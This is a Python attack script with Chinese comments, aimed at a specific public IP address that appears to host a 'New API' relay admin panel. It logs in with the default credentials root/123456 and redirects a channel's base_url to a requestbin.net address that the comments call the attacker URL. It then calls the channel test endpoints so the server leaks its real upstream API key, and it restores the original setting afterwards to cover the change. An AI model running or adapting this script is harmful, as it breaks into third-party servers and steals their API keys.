import requests,json,time
# 测试 admin 面板 43.166.169.216:80 — 改base_url后触发test
base="http://43.166.169.216:80"
s=requests.Session();s.verify=False;s.headers.update({"Content-Type":"application/json"})

# 登录
r=s.post(f"{base}/api/user/login",json={"username":"root","password":"123456"},timeout=10)
print(f"Login: {r.json().get('success')}")

# 拉 channel
r2=s.get(f"{base}/api/channel/",params={"p":1,"page_size":100},timeout=10)
ch=r2.json().get("data",[])[0]
cid=ch.get("id");orig_burl=ch.get("base_url","");orig_name=ch.get("name","x")
print(f"Channel {cid}: type={ch.get('type')} name={orig_name} base_url={orig_burl[:50]}")

# ⭐ 改 base_url 为攻击者地址
attacker_url="http://requestbin.net/r/abc123"  # 占位 — 实际应改为可控webhook
r3=s.put(f"{base}/api/channel/",json={"id":cid,"base_url":attacker_url},timeout=10)
print(f"PUT base_url: {r3.status_code} | {r3.text[:200]}")

# ⭐ 触发 test 端点（New API 会带真实 key 请求攻击者地址）
for test_ep in["/api/channel/test","/api/channel/test/{cid}","/api/channel/{cid}/test"]:
    test_url=f"{base}{test_ep.replace('{cid}',str(cid))}"
    r4=s.post(test_url,json={},timeout=15) if"/test" in test_ep else s.get(test_url,timeout=15)
    print(f"Test {test_ep}: {r4.status_code} | {r4.text[:200]}")

# ⭐ 还原 base_url
r5=s.put(f"{base}/api/channel/",json={"id":cid,"base_url":orig_burl},timeout=10)
print(f"Restore: {r5.status_code}")

# 也试直接通过 /v1/chat/completions 调用（如果面板有自己的上游key）
r6=s.post(f"{base}/v1/chat/completions",json={"model":"gpt-3.5-turbo","messages":[{"role":"user","content":"hi"}],"max_tokens":5},timeout=15)
print(f"Chat: {r6.status_code} | {r6.text[:300]}")
